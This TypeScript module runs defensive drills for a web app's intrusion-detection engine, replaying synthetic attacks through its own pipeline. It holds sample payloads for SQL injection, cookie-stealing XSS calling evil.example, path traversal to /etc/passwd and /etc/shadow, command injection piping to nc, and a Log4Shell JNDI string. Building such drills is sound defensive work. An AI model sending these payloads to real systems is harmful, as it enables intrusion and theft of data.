import type { DrillScenario } from "../../shared/defense";
import type { DefenseEngine, RequestSample } from "./engine";

/**
 * Drills replay realistic attack traffic through the same detection and
 * response pipeline that real requests use, so the defense can be exercised
 * on demand. Sources come from the RFC 5737 documentation ranges and every
 * resulting event is flagged as synthetic.
 */

type Step =
  | { kind: "request"; sample: Omit<RequestSample, "ip" | "synthetic"> }
  | { kind: "authfail"; path: string };

const BROWSER_UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/126.0 Safari/537.36";

const req = (
  method: string,
  path: string,
  query = "",
  body = "",
  userAgent = BROWSER_UA
): Step => ({ kind: "request", sample: { method, path, query, body, userAgent } });

const SCRIPTS: Record<Exclude<DrillScenario, "full" | "flood">, Step[]> = {
  sqli: [
    req("GET", "/api/agents", "id=1%27%20OR%20%271%27=%271"),
    req("GET", "/api/agents", "id=1%20UNION%20SELECT%20username,password%20FROM%20users--"),
    req("POST", "/api/login", "", "admin' --\nx"),
    req("GET", "/api/battles", "sort=1;DROP%20TABLE%20battles"),
    req("GET", "/api/agents", "id=1%20AND%20SLEEP(5)"),
  ],
  xss: [
    req("GET", "/search", "q=%3Cscript%3Ealert(document.cookie)%3C/script%3E"),
    req("POST", "/api/profile", "", '<img src=x onerror="fetch(\'//evil.example/c?\'+document.cookie)">'),
    req("GET", "/search", "q=%3Csvg%20onload=alert(1)%3E"),
    req("POST", "/api/comment", "", '<iframe src="//evil.example"></iframe>'),
  ],
  traversal: [
    req("GET", "/static/../../../../etc/passwd"),
    req("GET", "/download", "file=..%2F..%2F..%2Fetc%2Fshadow"),
    req("GET", "/download", "file=%252e%252e%252f%252e%252e%252fetc%252fpasswd"),
    req("GET", "/view", "page=....//....//proc/self/environ"),
  ],
  cmdi: [
    req("GET", "/api/ping", "host=8.8.8.8;cat%20/etc/passwd"),
    req("POST", "/api/convert", "", "file.png | nc 203.0.113.9 4444"),
    req("GET", "/api/lookup", "domain=example.com%26%26whoami"),
    req("GET", "/", "", "", "${jndi:ldap://evil.example/a}"),
  ],
  scanner: [
    req("GET", "/.env", "", "", "Mozilla/5.0 Nikto/2.5.0"),
    req("GET", "/.git/config", "", "", "Mozilla/5.0 Nikto/2.5.0"),
    req("GET", "/wp-login.php", "", "", "WPScan v3.8"),
    req("GET", "/phpmyadmin/index.php", "", "", "Nuclei - Open-source project"),
    req("GET", "/actuator/env", "", "", "sqlmap/1.8"),
    req("GET", "/backup.sql", "", "", "gobuster/3.6"),
  ],
  bruteforce: Array.from({ length: 12 }, (): Step => ({ kind: "authfail", path: "/api/oauth/login" })),
};

const MAX_RUNNING_DRILLS = 4;
let running = 0;

function randomDrillIp(): string {
  const net = Math.random() < 0.5 ? "203.0.113" : "198.51.100";
  return `${net}.${1 + Math.floor(Math.random() * 254)}`;
}

function play(engine: DefenseEngine, ip: string, step: Step): void {
  const gate = engine.gate(ip, true);
  if (!gate.allow) return;
  if (step.kind === "authfail") {
    engine.inspect({ ip, method: "POST", path: step.path, synthetic: true, userAgent: BROWSER_UA });
    engine.recordResponse(ip, 401, step.path, true);
  } else {
    engine.inspect({ ...step.sample, ip, synthetic: true });
  }
}

function runScript(engine: DefenseEngine, steps: Step[], intervalMs: number, startDelay = 0): Promise<string> {
  const ip = randomDrillIp();
  return new Promise(resolve => {
    steps.forEach((step, i) => {
      setTimeout(() => {
        play(engine, ip, step);
        if (i === steps.length - 1) resolve(ip);
      }, startDelay + i * intervalMs);
    });
  });
}

function runFlood(engine: DefenseEngine, startDelay = 0): Promise<string> {
  const ip = randomDrillIp();
  const total = engine.config.floodLimit + 150;
  const perTick = 50;
  return new Promise(resolve => {
    let sent = 0;
    const start = () => {
      const timer = setInterval(() => {
        for (let i = 0; i < perTick && sent < total; i++, sent++) {
          play(engine, ip, req("GET", "/api/trpc/agents.getAll"));
        }
        if (sent >= total) {
          clearInterval(timer);
          resolve(ip);
        }
      }, 100);
    };
    setTimeout(start, startDelay);
  });
}

export interface DrillResult {
  started: boolean;
  scenario: DrillScenario;
  message: string;
}

export function runDrill(engine: DefenseEngine, scenario: DrillScenario): DrillResult {
  if (running >= MAX_RUNNING_DRILLS) {
    return { started: false, scenario, message: "Too many drills running, wait for them to finish" };
  }
  running++;

  let done: Promise<unknown>;
  if (scenario === "flood") {
    done = runFlood(engine);
  } else if (scenario === "full") {
    done = Promise.all([
      runScript(engine, SCRIPTS.scanner, 350),
      runScript(engine, SCRIPTS.sqli, 450, 600),
      runScript(engine, SCRIPTS.xss, 500, 1200),
      runScript(engine, SCRIPTS.traversal, 450, 1800),
      runScript(engine, SCRIPTS.cmdi, 500, 2400),
      runScript(engine, SCRIPTS.bruteforce, 200, 3000),
      runFlood(engine, 4000),
    ]);
  } else {
    done = runScript(engine, SCRIPTS[scenario], scenario === "bruteforce" ? 200 : 450);
  }

  done.finally(() => {
    running--;
  });
  return { started: true, scenario, message: `Drill "${scenario}" started` };
}
